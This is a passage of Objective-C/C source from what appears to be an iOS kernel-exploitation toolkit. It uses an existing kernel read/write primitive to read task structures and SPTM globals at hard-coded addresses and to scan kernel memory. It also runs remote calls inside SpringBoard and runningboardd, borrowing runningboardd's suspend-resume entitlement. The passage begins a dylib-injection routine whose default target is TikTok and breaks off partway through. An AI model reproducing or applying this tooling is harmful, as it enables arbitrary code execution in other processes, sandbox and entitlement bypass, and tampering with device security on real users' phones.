 *   thread + 0x42b = flags byte (active bit0, started bit2, parked bit6)
 *   thread + 0x42c = ast (uint32)
 * pid_suspend sets pidsuspended + user_stop_count + suspend_count and parks
 * every thread in thread_apc_ast.  pid_resume (syscall 434) is the only safe
 * path: release_task_hold(PIDSUSPEND) clears pidsuspended, decrements
 * user_stop_count to zero, calls task_release_locked, decrements
 * suspend_count to zero, and thread_release wakes every parked thread through
 * thread_wakeup_thread.  Demo's sandbox lacks the entitlement, while
 * runningboardd carries com.apple.private.process.suspend-resume.any, so the
 * syscall is dispatched inside runningboardd through RemoteCall. */
static BOOL RCDuoReadTaskSuspendState(uint64_t task,
                                      uint32_t *suspendOut,
                                      uint32_t *userStopOut,
                                      uint32_t *pidsuspendedOut,
                                      uint32_t *frozenOut,
                                      krw_log_block_t logger) {
    if (!task) return NO;
    uint64_t counts = 0, stateQword = 0;
    NSError *readError = nil;
    /* Two individual worker reads are much faster than one bulk read
     * session (whose begin/end round trips each cost ~1.5s), so this helper
     * can be polled cheaply while the user brings TikTok to the foreground. */
    BOOL readOK = RCRead64(task + 0x80, &counts, &readError,
                           @"resume task counts") &&
        RCRead64(task + 0x410, &stateQword, &readError,
                 @"resume task state qword");
    if (!readOK) {
        RCLog(logger,
              @"RC DUO RESUME state_read_failed task=0x%016llx err=%@",
              (unsigned long long)task,
              readError.localizedDescription ?: @"?");
        return NO;
    }
    uint32_t suspendCount = (uint32_t)counts;
    uint32_t userStopCount = (uint32_t)(counts >> 32);
    uint32_t pidsuspended = (uint32_t)((stateQword >> 16) & 0xffU);
    uint32_t frozen = (uint32_t)((stateQword >> 24) & 0xffU);
    RCLog(logger,
          @"RC DUO RESUME state task=0x%016llx suspend=%u user_stop=%u pidsuspended=%u frozen=%u q410=0x%016llx",
          (unsigned long long)task, suspendCount, userStopCount,
          pidsuspended, frozen, (unsigned long long)stateQword);
    if (suspendOut) *suspendOut = suspendCount;
    if (userStopOut) *userStopOut = userStopCount;
    if (pidsuspendedOut) *pidsuspendedOut = pidsuspended;
    if (frozenOut) *frozenOut = frozen;
    return YES;
}

/* ---- DockMotion: Core Animation on SpringBoard's dock view via RemoteCall ---- */

static BOOL RCDuoDockMotionMessage(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t msgSend, uint64_t receiver, const char *selector,
    NSUInteger argc, uint64_t a1, uint64_t a2, uint64_t *result,
    krw_log_block_t logger, NSError **error, NSString *label) {
    uint64_t out = 0;
    BOOL ok = RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
        exceptionPort, pending, pendingActive, msgSend, receiver, selector,
        argc, a1, a2, 0, 0, &out, logger, error);
    RCLog(logger, @"RC DUO DOCK call=%@ sel=%s ok=%d ret=0x%016llx",
          label, selector, ok, (unsigned long long)out);
    if (ok && result) *result = out;
    return ok;
}

/* BFS the view tree under the first window's rootViewController.view and
 * return the first view whose class name contains "Dock". */
static BOOL RCDuoDockFindView(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t msgSend, uint64_t targetProc, uint64_t rootView,
    uint64_t *dockOut, krw_log_block_t logger, NSError **error) {
    uint64_t objectGetClassFn = 0, classGetNameFn = 0;
    if (!RCDuoResolveRemoteSymbol("object_getClass", &objectGetClassFn, error) ||
        !RCDuoResolveRemoteSymbol("class_getName", &classGetNameFn, error))
        return NO;

    enum { kDockMaxViews = 256 };
    uint64_t queue[kDockMaxViews];
    unsigned head = 0, tail = 0, logged = 0;
    queue[tail++] = rootView;

    while (head < tail) {
        uint64_t view = queue[head++];
        uint64_t cls = 0, namePtr = 0, subviews = 0, count = 0;
        if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objectGetClassFn,
                view, 0, 0, 0, &cls, logger, error, @"dock-getclass")) return NO;
        if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, classGetNameFn,
                cls, 0, 0, 0, &namePtr, logger, error, @"dock-getname")) return NO;
        char nameBuf[64] = {0};
        if (namePtr && RCDuoReadTargetMemoryViaAperture(targetProc,
                namePtr, nameBuf, sizeof(nameBuf) - 1, logger, NULL)) {
            if (logged < 32) {
                RCLog(logger, @"RC DUO DOCK tree view=0x%016llx class=%s",
                      (unsigned long long)view, nameBuf);
                ++logged;
            }
            if (strstr(nameBuf, "Dock") != NULL) {
                RCLog(logger, @"RC DUO DOCK found=0x%016llx class=%s",
                      (unsigned long long)view, nameBuf);
                *dockOut = view;
                return YES;
            }
        }
        if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, msgSend, view,
                "subviews", 0, 0, 0, &subviews, logger, error,
                @"dock-subviews")) return NO;
        if (!subviews) continue;
        if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, msgSend, subviews,
                "count", 0, 0, 0, &count, logger, error, @"dock-count")) return NO;
        for (uint64_t i = 0; i < count && tail < kDockMaxViews; ++i) {
            uint64_t child = 0;
            if (!RCDuoDockMotionMessage(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending, pendingActive,
                    msgSend, subviews, "objectAtIndex:", 1, i, 0, &child,
                    logger, error, @"dock-child")) return NO;
            if (child) queue[tail++] = child;
        }
    }
    return NO;
}

static BOOL RCDuoDockMotionBody(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t targetProc, uint64_t msgSend, NSString *motion,
    double duration, double amplitude, krw_log_block_t logger,
    NSError **error) {
    uint64_t mallocFn = 0, setjmpFn = 0, scratch = 0;
    if (!RCDuoResolveRemoteSymbol("malloc", &mallocFn, error) ||
        !RCDuoResolveRemoteSymbol("setjmp", &setjmpFn, error)) return NO;
    if (!RCDuoCallRemote(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn, 0x400, 0, 0, 0,
            &scratch, logger, error, @"dock-scratch")) return NO;
    scratch &= kDuoUserVAMask;
    if (!scratch) {
        if (error) *error = RCError(411, @"dock scratch malloc returned null");
        return NO;
    }

    /* literals at scratch + i*0x30:
     * 0x000 transform.translation.y  0x030 {CGPoint=dd}
     * 0x060 transform.scale          0x090 transform.rotation.z
     * 0x0C0 easeInEaseOut
     * CGPoint bytes: 0x200 (+i*0x10), from/to/duration strings: 0x240/0x260/0x280,
     * "duration": 0x2C0, "repeatCount": 0x2E0 */
    static const char *literals[] = {
        "transform.translation.y", "{CGPoint=dd}", "transform.scale",
        "transform.rotation.z", "easeInEaseOut"
    };
    for (size_t i = 0; i < sizeof(literals) / sizeof(literals[0]); ++i) {
        if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, scratch + i * 0x30,
                (const uint8_t *)literals[i], strlen(literals[i]) + 1,
                setjmpFn, logger, error)) return NO;
    }

    uint64_t UIApplication = RCDuoClass(signer, "UIApplication");
    uint64_t CABasicAnimation = RCDuoClass(signer, "CABasicAnimation");
    uint64_t CAMediaTimingFunction = RCDuoClass(signer, "CAMediaTimingFunction");
    uint64_t NSString = RCDuoClass(signer, "NSString");
    uint64_t NSValueCls = RCDuoClass(signer, "NSValue");
    uint64_t NSDecimalNumber = RCDuoClass(signer, "NSDecimalNumber");
    uint64_t NSNumberCls = RCDuoClass(signer, "NSNumber");
    uint64_t NSMutableArray = RCDuoClass(signer, "NSMutableArray");
    uint64_t CAKeyframeAnimation = RCDuoClass(signer, "CAKeyframeAnimation");
    if (!UIApplication || !CABasicAnimation || !CAMediaTimingFunction ||
        !NSString || !NSValueCls || !NSDecimalNumber || !NSNumberCls ||
        !NSMutableArray || !CAKeyframeAnimation) {
        if (error) *error = RCError(412, @"dock class translation failed");
        return NO;
    }

    uint64_t app = 0, windows = 0, win = 0, rootVC = 0, rootView = 0;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, UIApplication,
            "sharedApplication", 0, 0, 0, &app, logger, error, @"dock-app")) return NO;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, app, "windows",
            0, 0, 0, &windows, logger, error, @"dock-windows")) return NO;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, windows,
            "firstObject", 0, 0, 0, &win, logger, error, @"dock-window")) return NO;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, win,
            "rootViewController", 0, 0, 0, &rootVC, logger, error,
            @"dock-rootvc")) return NO;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, rootVC, "view",
            0, 0, 0, &rootView, logger, error, @"dock-rootview")) return NO;

    uint64_t dock = 0;
    if (!RCDuoDockFindView(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, targetProc,
            rootView, &dock, logger, error)) {
        if (error) *error = RCError(410, @"dock view not found in SpringBoard");
        return NO;
    }

    uint64_t layer = 0;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, dock, "layer",
            0, 0, 0, &layer, logger, error, @"dock-layer")) return NO;

#define DOCK_STR(off, out) \
    RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions, \
        exceptionPort, pending, pendingActive, msgSend, NSString, \
        "stringWithUTF8String:", 1, scratch + (off), 0, &(out), \
        logger, error, @"dock-string")

    BOOL isPulse = [motion isEqualToString:@"pulse"];
    BOOL isWobble = [motion isEqualToString:@"wobble"];
    uint64_t kpStr = 0, tfStr = 0, encStr = 0;
    if (!DOCK_STR(isPulse ? 0x60 : (isWobble ? 0x90 : 0x00), kpStr)) return NO;
    if (!DOCK_STR(0x30, encStr)) return NO;
    if (!DOCK_STR(0xC0, tfStr)) return NO;

    uint64_t anim = 0, dummy = 0;
    if (!isPulse && !isWobble) {
        if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, msgSend,
                CAKeyframeAnimation, "animationWithKeyPath:", 1, kpStr, 0,
                &anim, logger, error, @"dock-anim-bob")) return NO;
        double pts[3][2] = { {0.0, 0.0}, {0.0, amplitude}, {0.0, 0.0} };
        uint64_t vals[3] = {0};
        for (int i = 0; i < 3; ++i) {
            if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive,
                    scratch + 0x200 + (uint64_t)i * 0x10,
                    (const uint8_t *)pts[i], 16, setjmpFn, logger, error))
                return NO;
            if (!RCDuoDockMotionMessage(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, msgSend, NSValueCls,
                    "valueWithBytes:objCType:", 2,
                    scratch + 0x200 + (uint64_t)i * 0x10, encStr, &vals[i],
                    logger, error, @"dock-cgval")) return NO;
        }
        uint64_t arr = 0;
        if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, msgSend, NSMutableArray,
                "array", 0, 0, 0, &arr, logger, error, @"dock-arr")) return NO;
        for (int i = 0; i < 3; ++i) {
            if (!RCDuoDockMotionMessage(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending, pendingActive,
                    msgSend, arr, "addObject:", 1, vals[i], 0, &dummy,
                    logger, error, @"dock-arr-add")) return NO;
        }
        if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, msgSend, anim,
                "setValues:", 1, arr, 0, &dummy, logger, error,
                @"dock-set-values")) return NO;
    } else {
        if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, msgSend, CABasicAnimation,
                "animationWithKeyPath:", 1, kpStr, 0, &anim, logger, error,
                isPulse ? @"dock-anim-pulse" : @"dock-anim-wobble")) return NO;
        char fromStr[32], toStr[32];
        if (isPulse) {
            snprintf(fromStr, sizeof(fromStr), "1.0");
            snprintf(toStr, sizeof(toStr), "%.4f", 1.0 + amplitude / 100.0);
        } else {
            snprintf(fromStr, sizeof(fromStr), "%.4f", -amplitude / 100.0);
            snprintf(toStr, sizeof(toStr), "%.4f", amplitude / 100.0);
        }
        if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, scratch + 0x240,
                (const uint8_t *)fromStr, strlen(fromStr) + 1, setjmpFn,
                logger, error)) return NO;
        if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, scratch + 0x260,
                (const uint8_t *)toStr, strlen(toStr) + 1, setjmpFn, logger,
                error)) return NO;
        uint64_t fromStrObj = 0, toStrObj = 0, fromNum = 0, toNum = 0;
        if (!DOCK_STR(0x240, fromStrObj)) return NO;
        if (!DOCK_STR(0x260, toStrObj)) return NO;
        if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, msgSend,
                NSDecimalNumber, "decimalNumberWithString:", 1, fromStrObj, 0,
                &fromNum, logger, error, @"dock-from-num")) return NO;
        if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, msgSend,
                NSDecimalNumber, "decimalNumberWithString:", 1, toStrObj, 0,
                &toNum, logger, error, @"dock-to-num")) return NO;
        if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, msgSend, anim,
                "setFromValue:", 1, fromNum, 0, &dummy, logger, error,
                @"dock-set-from")) return NO;
        if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, msgSend, anim,
                "setToValue:", 1, toNum, 0, &dummy, logger, error,
                @"dock-set-to")) return NO;
        if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, msgSend, anim,
                "setAutoreverses:", 1, 1, 0, &dummy, logger, error,
                @"dock-set-rev")) return NO;
    }

    char durStr[32];
    snprintf(durStr, sizeof(durStr), "%.3f", duration);
    if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, scratch + 0x280,
            (const uint8_t *)durStr, strlen(durStr) + 1, setjmpFn, logger,
            error)) return NO;
    if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, scratch + 0x2C0,
            (const uint8_t *)"duration", 9, setjmpFn, logger, error)) return NO;
    if (!RCDuoRemoteSpill(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, scratch + 0x2E0,
            (const uint8_t *)"repeatCount", 12, setjmpFn, logger, error)) return NO;

    uint64_t durStrObj = 0, durNum = 0, keyDur = 0, keyRep = 0, repNum = 0;
    if (!DOCK_STR(0x280, durStrObj)) return NO;
    if (!DOCK_STR(0x2C0, keyDur)) return NO;
    if (!DOCK_STR(0x2E0, keyRep)) return NO;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend,
            NSDecimalNumber, "decimalNumberWithString:", 1, durStrObj, 0,
            &durNum, logger, error, @"dock-dur-num")) return NO;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, anim,
            "setValue:forKey:", 2, durNum, keyDur, &dummy, logger, error,
            @"dock-set-duration")) return NO;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, NSNumberCls,
            "numberWithInteger:", 1, 1000000, 0, &repNum, logger, error,
            @"dock-rep-num")) return NO;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, anim,
            "setValue:forKey:", 2, repNum, keyRep, &dummy, logger, error,
            @"dock-set-repeat")) return NO;

    uint64_t tf = 0;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend,
            CAMediaTimingFunction, "functionWithName:", 1, tfStr, 0, &tf,
            logger, error, @"dock-tf")) return NO;
    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, anim,
            "setTimingFunction:", 1, tf, 0, &dummy, logger, error,
            @"dock-set-tf")) return NO;

    if (!RCDuoDockMotionMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, msgSend, layer,
            "addAnimation:forKey:", 2, anim, keyDur, &dummy, logger, error,
            @"dock-add-anim")) return NO;

#undef DOCK_STR

    RCLog(logger,
        @"RC DUO DOCK motion=%@ duration=%.2f amp=%.2f dock=0x%016llx done=1",
        motion, duration, amplitude, (unsigned long long)dock);
    return YES;
}

BOOL krw_duo_dock_motion(NSString *motion, double duration, double amplitude,
                         krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready() ||
        !gRCDuoWorkerIO || gRCDuoWorkerIO->fd < 0) {
        if (error) *error = RCError(400, @"RemoteCall prerequisites not ready");
        return NO;
    }
    NSString *heldMotion = [motion copy];
    RCDuoRemoteBody body = ^BOOL(
        RCDuoPACSigner *signer, uint64_t targetThread,
        uint64_t targetOriginalOptions, mach_port_t exceptionPort,
        RCDuoExceptionMessage *pending, BOOL *pendingActive,
        uint64_t targetProc, pid_t targetPID, krw_log_block_t bodyLogger,
        NSError **bodyError) {
        uint64_t msgSend = 0;
        if (!RCDuoResolveRemoteSymbol("objc_msgSend", &msgSend, bodyError) ||
            !msgSend) return NO;
        return RCDuoDockMotionBody(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, targetProc, msgSend,
            heldMotion, duration, amplitude, bodyLogger, bodyError);
    };
    return RCRunDuoRemoteCall(NO, "SpringBoard", -1, body, nil, NULL, logger,
                              error);
}

static BOOL RCReadSptmMaybeSlid(const char *name, uint64_t address,
                                uint64_t slide, BOOL trySlidFirst,
                                uint64_t *out, krw_log_block_t logger) {
    uint64_t candidates[2];
    int n = 0;
    if (trySlidFirst) {
        candidates[n++] = address + slide;
        candidates[n++] = address;
    } else {
        candidates[n++] = address;
        candidates[n++] = address + slide;
    }
    for (int i = 0; i < n; i++) {
        uint64_t v = 0;
        NSError *e = nil;
        if (RCRead64(candidates[i], &v, &e, @"sptm")) {
            RCLog(logger, @"RC DUO SPTM_RD %s addr=0x%016llx value=0x%016llx",
                  name, (unsigned long long)candidates[i],
                  (unsigned long long)v);
            if (out) *out = v;
            return YES;
        }
        RCLog(logger, @"RC DUO SPTM_RD %s addr=0x%016llx FAIL error=%@",
              name, (unsigned long long)candidates[i],
              e.localizedDescription ?: @"read failed");
    }
    return NO;
}

static void RCReadSptmWord(const char *name, uint64_t address,
                           krw_log_block_t logger) {
    uint64_t v = 0;
    NSError *e = nil;
    if (RCRead64(address, &v, &e, @"sptm")) {
        RCLog(logger, @"RC DUO SPTM_RD %s addr=0x%016llx value=0x%016llx",
              name, (unsigned long long)address, (unsigned long long)v);
    } else {
        RCLog(logger, @"RC DUO SPTM_RD %s addr=0x%016llx FAIL error=%@",
              name, (unsigned long long)address,
              e.localizedDescription ?: @"read failed");
    }
}

static void RCReadSptmByte(const char *name, uint64_t address,
                           krw_log_block_t logger) {
    uint8_t b = 0;
    NSError *e = nil;
    if (RCRead(address, &b, sizeof(b), &e, @"sptm")) {
        RCLog(logger, @"RC DUO SPTM_RD %s addr=0x%016llx value=0x%02x",
              name, (unsigned long long)address, (unsigned int)b);
    } else {
        RCLog(logger, @"RC DUO SPTM_RD %s addr=0x%016llx FAIL error=%@",
              name, (unsigned long long)address,
              e.localizedDescription ?: @"read failed");
    }
}

static void RCReadSptmDeviceTree(krw_log_block_t logger) {
    io_registry_entry_t dt = IORegistryEntryFromPath(kIOMainPortDefault,
                                                     "IODeviceTree:/");
    if (!dt) {
        RCLog(logger, @"RC DUO SPTM_DT root unavailable");
        return;
    }
    const char *keys[] = {"verify-gmmu-tlbis-at-sync", "model", "target-type",
                          "boot-args"};
    for (size_t i = 0; i < sizeof(keys) / sizeof(keys[0]); i++) {
        CFStringRef key = CFStringCreateWithCString(kCFAllocatorDefault,
                                                    keys[i],
                                                    kCFStringEncodingUTF8);
        CFTypeRef prop = key ? IORegistryEntryCreateCFProperty(
            dt, key, kCFAllocatorDefault, 0) : NULL;
        if (key) CFRelease(key);
        if (!prop) {
            RCLog(logger, @"RC DUO SPTM_DT %s absent", keys[i]);
            continue;
        }
        if (CFGetTypeID(prop) == CFDataGetTypeID()) {
            CFDataRef data = (CFDataRef)prop;
            const uint8_t *bytes = CFDataGetBytePtr(data);
            CFIndex len = CFDataGetLength(data);
            unsigned long long v = 0;
            for (CFIndex k = 0; k < len && k < 8; k++)
                v = (v << 8) | bytes[k];
            RCLog(logger, @"RC DUO SPTM_DT %s bytes=%ld beval=0x%llx",
                  keys[i], (long)len, v);
        } else if (CFGetTypeID(prop) == CFStringGetTypeID()) {
            char buf[256];
            if (CFStringGetCString((CFStringRef)prop, buf, sizeof(buf),
                                   kCFStringEncodingUTF8)) {
                RCLog(logger, @"RC DUO SPTM_DT %s string=%s", keys[i], buf);
            }
        } else {
            RCLog(logger, @"RC DUO SPTM_DT %s type=%lu", keys[i],
                  (unsigned long)CFGetTypeID(prop));
        }
        CFRelease(prop);
    }
    io_iterator_t it = 0;
    int dartCount = 0;
    if (IORegistryEntryCreateIterator(dt, kIOServicePlane,
            kIORegistryIterateRecursively, &it) == KERN_SUCCESS && it) {
        io_object_t e = 0;
        int nodes = 0;
        while ((e = IOIteratorNext(it))) {
            io_name_t nm;
            if (IORegistryEntryGetName(e, nm) == KERN_SUCCESS) {
                if (strstr(nm, "dart") || strstr(nm, "DART")) {
                    dartCount++;
                    if (dartCount <= 8)
                        RCLog(logger, @"RC DUO SPTM_DT dart node=%s", nm);
                }
            }
            IOObjectRelease(e);
            if (++nodes >= 4000) break;
        }
        IOObjectRelease(it);
    }
    RCLog(logger, @"RC DUO SPTM_DT dart_count=%d", dartCount);
    IOObjectRelease(dt);
}


static void RCScanSptmPointerCandidates(krw_log_block_t logger, KRWInfo info) {
    const uint64_t start = info.kernelBase;
    const uint64_t len = 0x02000000ULL; /* bounded 32 MB of kernel image */
    const size_t chunk = 0x40000;       /* 256 KB */
    uint8_t *buf = malloc(chunk);
    if (!buf) return;
    unsigned long long found = 0, printed = 0, profiled = 0;
    RCLog(logger, @"RC DUO SPTM_SCAN begin range=0x%016llx-0x%016llx",
          (unsigned long long)start, (unsigned long long)(start + len));
    for (uint64_t off = 0; off < len; off += chunk) {
        size_t n = (len - off < chunk) ? (size_t)(len - off) : chunk;
        int st = krw_kreadbuf(start + off, buf, n);
        if (st != KRWStatusOK) {
            RCLog(logger, @"RC DUO SPTM_SCAN chunk_fail at=0x%016llx status=%d",
                  (unsigned long long)(start + off), st);
            continue;
        }
        for (size_t i = 0; i + 8 <= n; i += 8) {
            uint64_t v = 0;
            memcpy(&v, buf + i, sizeof(v));
            if (v < 0xfffffff027000000ULL || v >= 0xfffffff028000000ULL)
                continue;
            found++;
            if (printed < 24) {
                printed++;
                RCLog(logger, @"RC DUO SPTM_CAND slot=0x%016llx value=0x%016llx",
                      (unsigned long long)(start + off + i),
                      (unsigned long long)v);
            }
            if (profiled < 3) {
                profiled++;
                uint64_t f60 = 0, f78 = 0, f638 = 0;
                NSError *ce = nil;
                BOOL ok60 = RCRead64(v + 0x60, &f60, &ce, @"cand");
                BOOL ok78 = RCRead64(v + 0x78, &f78, &ce, @"cand");
                BOOL ok638 = RCRead64(v + 0x638, &f638, &ce, @"cand");
                BOOL canon78 = ok78 && (f78 >> 48) == 0xFFFF;
                RCLog(logger, @"RC DUO SPTM_HCAND ptr=0x%016llx f60=0x%016llx(ok=%d) f78=0x%016llx(ok=%d canon=%d) f638=0x%016llx(ok=%d) lookslike=%d",
                      (unsigned long long)v, (unsigned long long)f60, ok60,
                      (unsigned long long)f78, ok78, canon78,
                      (unsigned long long)f638, ok638,
                      (ok60 && f60 && canon78 && ok638));
            }
        }
    }
    free(buf);
    RCLog(logger, @"RC DUO SPTM_SCAN done found=%llu printed=%llu profiled=%llu",
          found, printed, profiled);
}

BOOL krw_duo_sptm_read(krw_log_block_t logger, NSError **error) {
    if (!krw_is_ready()) {
        if (error) *error = RCError(401, @"kernel read not ready");
        return NO;
    }
    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    RCLog(logger, @"RC DUO SPTM_BEGIN slide=0x%016llx base=0x%016llx",
          (unsigned long long)slide, (unsigned long long)info.kernelBase);

    /* DeviceTree first: it never touches the KRW read path that can hang. */
    RCReadSptmDeviceTree(logger);

    /* The H global address is from the SPTM disassembly VA space
     * (base 0xfffffff027000000). Try it with the kernel slide applied. */
    uint64_t hSlid = 0xfffffff0270921B8ULL + slide;
    uint64_t H = 0;
    NSError *hError = nil;
    BOOL hasH = RCRead64(hSlid, &H, &hError, @"sptm");
    RCLog(logger, @"RC DUO SPTM_RD H_global addr=0x%016llx ok=%d value=0x%016llx error=%@",
          (unsigned long long)hSlid, hasH, (unsigned long long)H,
          hError.localizedDescription ?: @"none");
    BOOL hCanonical = hasH && H != 0 && (H >> 48) == 0xFFFF;
    RCLog(logger, @"RC DUO SPTM_HCANON value=0x%016llx canonical=%d",
          (unsigned long long)H, hCanonical);
    BOOL tryUnslid = [[NSUserDefaults standardUserDefaults] boolForKey:@"sptmUnslid"];
    if (!hCanonical && tryUnslid) {
        uint64_t H0 = 0;
        NSError *e0 = nil;
        BOOL ok0 = RCRead64(0xfffffff0270921B8ULL, &H0, &e0, @"sptm");
        RCLog(logger, @"RC DUO SPTM_RD H_global_unslid addr=0xfffffff0270921b8 ok=%d value=0x%016llx error=%@",
              ok0, (unsigned long long)H0, e0.localizedDescription ?: @"none");
        if (ok0 && H0 && (H0 >> 48) == 0xFFFF) {
            hasH = YES; hCanonical = YES; H = H0;
        }
    }
    RCScanSptmPointerCandidates(logger, info);
    RCLog(logger, @"RC DUO SPTM_NOTE state_object@0xfffffc000006C1F0 skipped: AGX firmware VA space, previous read hung here");

    if (hCanonical) {
        RCReadSptmWord("H+0x60_ttbat_lock", H + 0x60, logger);
        RCReadSptmWord("H+0x78_slot_array", H + 0x78, logger);
        RCReadSptmWord("H+0x80_enabled_flags", H + 0x80, logger);
        RCReadSptmWord("H+0x138_slot_ctx", H + 0x138, logger);
        RCReadSptmWord("H+0x638_gate", H + 0x638, logger);
        RCReadSptmWord("H+0x648_gate27_2", H + 0x648, logger);
        uint64_t slotCtx = 0;
        NSError *slotErr = nil;
        if (RCRead64(H + 0x138, &slotCtx, &slotErr, @"sptm") && slotCtx &&
            (slotCtx >> 48) == 0xFFFF) {
            RCReadSptmWord("slotCtx+0x18_context_id", slotCtx + 0x18, logger);
        } else {
            RCLog(logger, @"RC DUO SPTM_RD slotCtx skip value=0x%016llx canonical=0",
                  (unsigned long long)slotCtx);
        }
    } else {
        RCLog(logger, @"RC DUO SPTM_NOTE H is not a kernel pointer: H+offsets reads skipped (no dereference of garbage)");
    }
    RCLog(logger, @"RC DUO SPTM_DONE hasH=%d hCanonical=%d hasState=0",
          hasH, hCanonical);
    return hasH && hCanonical;
}

BOOL krw_duo_inject_dylib(const char *targetName, NSData *payload,
                          krw_log_block_t logger, NSError **error) {
    if (!payload || payload.length == 0) {
        if (error) *error = RCError(226, @"injection payload is empty");
        return NO;
    }
    const char *name = (targetName && *targetName) ? targetName : "TikTok";
    pid_t resolvedPID = -1;
    uint64_t resolvedTask = 0;
    if (krw_duo_remotecall_milestone_is_supported() && krw_is_ready() &&
        gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
        KRWInfo info = krw_info();
        uint64_t resolvedProc = 0;
        NSError *resolveError = nil;
        gRCProcFindLogger = logger;
        if (RCReadSessionBegin(&resolveError,
                               @"inject target pre-resolve")) {
            BOOL resolved = RCResolveProcByName(
                name, info.kernelSlide, &resolvedProc, &resolvedPID,
                &resolveError);
            if (resolved) {
                uint64_t rawRo = 0, rawTask = 0;
                NSError *mapError = nil;
                if (RCRead64(resolvedProc + o->proc_ro, &rawRo, &mapError,
                             @"pre-resolve proc_ro")) {
                    uint64_t ro = RCPointerForAccess(rawRo);
                    if (RCIsKernelPointer(ro) &&
                        RCRead64(ro + 0x8, &rawTask, &mapError,
                                 @"pre-resolve pr_task")) {
                        uint64_t task = RCPointerForAccess(rawTask);
                        if (RCIsKernelPointer(task)) resolvedTask = task;
                    }
                }
            }
            NSError *sessionError = nil;
            BOOL ended = RCReadSessionEnd(&sessionError,
                                          @"inject target pre-resolve");
            if (!ended && !resolveError) resolveError = sessionError;
            RCLog(logger,
                  @"RC DUO RESUME pre_resolve name=%s ok=%d pid=%d proc=0x%016llx task=0x%016llx err=%@",
                  name, resolved, resolvedPID,
                  (unsigned long long)resolvedProc,
                  (unsigned long long)resolvedTask,
                  resolveError.localizedDescription ?: @"none");
        }
        if (resolvedPID > 1 && resolvedTask) {
            uint32_t suspendCount = 0, userStopCount = 0;
            uint32_t pidsuspended = 0, frozen = 0;
            if (!RCDuoReadTaskSuspendState(resolvedTask, &suspendCount,
